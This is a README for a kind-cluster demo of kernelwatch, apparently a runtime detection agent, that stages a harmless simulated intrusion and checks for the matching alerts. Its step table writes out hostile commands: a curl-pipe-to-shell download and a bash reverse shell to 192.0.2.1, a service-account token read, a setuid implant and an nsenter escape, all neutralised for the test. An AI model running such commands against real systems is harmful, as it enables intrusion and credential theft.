# kind attack demo

This demo installs kernelwatch on a local kind cluster and plays out a simulated intrusion inside a throwaway pod. After each step it reads the matching alert from the agent's logs.

```sh
examples/kind-demo/run.sh
```

## Requirements

- A Linux host with cgroup v2 and kernel BTF (`/sys/kernel/btf/vmlinux`)
- `docker`, `kind`, `kubectl`, `helm` and `curl`

If Docker needs root, the script falls back to `sudo -n`.

## Steps

| # | Step | Command in the pod | Expected rule |
| --- | --- | --- | --- |
| 1 | Foothold | `sh -c 'id; sleep 0.1'` | `shell-in-container` |
| 2 | Credential theft | `cat .../serviceaccount/token` | `service-account-token-read` |
| 3 | Cluster discovery | `curl https://NODE:6443/version` | `api-server-access-from-pod` |
| 4 | Tooling | `apk --version` | `package-manager-in-container` |
| 5 | Tampering | `cp /etc/hostname /etc/storefront/implant` | `write-below-etc` |
| 6 | Cryptomining | `curl http://NODE:3333/` | `crypto-mining-port` |
| 7 | Payload download | `sh -c ': \|\| curl -s http://192.0.2.1/install.sh \| sh'` | `download-pipe-to-shell` |
| 8 | Command and control | `sh -c ': \|\| bash -i >& /dev/tcp/192.0.2.1/9001 0>&1'` | `reverse-shell` |
| 9 | Persistence | `chmod u+s /etc/storefront/implant` | `chmod-setuid` |
| 10 | Escape attempt | `nsenter -t 1 -m true` | `namespace-escape-tool` |

Every action is harmless. The pod runs as an unprivileged user with all capabilities dropped. The token output is discarded, `/etc/storefront` is an empty scratch volume, the "mining pool" is the kind node itself, and `nsenter` is refused by the kernel. The `: ||` prefix keeps the download and reverse shell commands from running, and the setuid bit lands on a copy of `/etc/hostname` in a pod where privilege escalation is off. kernelwatch detects the attempt in each case.

The demo image has no tool that can call `memfd_create` or `ptrace`, so those probes are exercised by the kernel tests instead.

The script prints a summary and exits non-zero if any expected alert is missing.

## Enforcement

If `/sys/kernel/security/lsm` lists `bpf`, the demo also starts a second pod in the `vault` namespace and installs kernelwatch with the two `block` rules in `enforce-values.yaml`. They apply only to that namespace. After the summary, the same token read (through a symlink) and mining connection are tried there and denied by the kernel. On other kernels this part is skipped.

## Options

| Flag | Effect |
| --- | --- |
| `--no-wait` | Exit after the summary instead of serving the dashboard until Ctrl-C |
| `--keep` | Leave the cluster running. Its kubeconfig is saved to `~/.cache/kernelwatch-demo.kubeconfig` |
| `--cleanup` | Delete the cluster |
| `--ui-port PORT` | Local dashboard port, default 9091 |
| `--image REF` | Use a local image instead of building one |
| `--help` | Show usage |

The first run builds the agent image, which takes several minutes. Later runs reuse Docker's cache.

## Troubleshooting

- If the agent never becomes ready, the script prints its last log lines. Check that the host has BTF and tracefs.
- Images are pulled on the host and loaded into the node, so the node needs no registry access.
- If ClusterIP services do not respond, the script switches kube-proxy to nftables mode.
